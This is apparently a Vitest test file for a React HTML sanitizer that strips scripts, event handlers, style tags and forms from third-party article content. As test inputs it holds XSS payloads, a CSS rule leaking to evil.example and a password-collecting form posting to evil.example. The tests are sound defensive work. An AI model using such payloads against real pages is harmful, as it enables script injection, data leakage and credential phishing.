/**
 * @vitest-environment jsdom
 */
import { describe, expect, it } from 'vitest';
import { createElement } from 'react';
import { renderToStaticMarkup } from 'react-dom/server';

import { SanitizerDiv, sanitizeHtml } from '#/components/DomPurify.js';

describe('sanitizeHtml', () => {
    it('strips script tags from third-party article HTML', () => {
        const malicious = '<p>Hello</p><script>alert("xss")</script>';
        expect(sanitizeHtml(malicious)).toBe('<p>Hello</p>');
    });

    it('strips inline event handlers from article HTML', () => {
        const malicious = '<img src="x" onerror="alert(1)" />';
        expect(sanitizeHtml(malicious)).toBe('<img src="x">');
    });

    it('preserves safe article markup', () => {
        const safe = '<p class="embed">Article body</p>';
        expect(sanitizeHtml(safe)).toBe('<p class="embed">Article body</p>');
    });

    it('strips style tags to prevent CSS-based exfiltration/UI redress', () => {
        const malicious = '<p>Hello</p><style>body { background: url("https://evil.example/leak") }</style>';
        expect(sanitizeHtml(malicious)).toBe('<p>Hello</p>');
    });

    it('strips form tags to prevent phishing forms in article content', () => {
        const malicious = '<p>Hello</p><form action="https://evil.example/collect"><input name="password"></form>';
        expect(sanitizeHtml(malicious)).toBe('<p>Hello</p>');
    });

    it('renders an SSR-safe empty shell before browser sanitization is available', () => {
        const html = renderToStaticMarkup(
            createElement(SanitizerDiv, {
                className: 'article-body',
                dangerouslySetInnerHTML: { __html: '<p>Article body</p><script>alert(1)</script>' },
            }),
        );

        expect(html).toBe('<div class="article-body"></div>');
    });
});
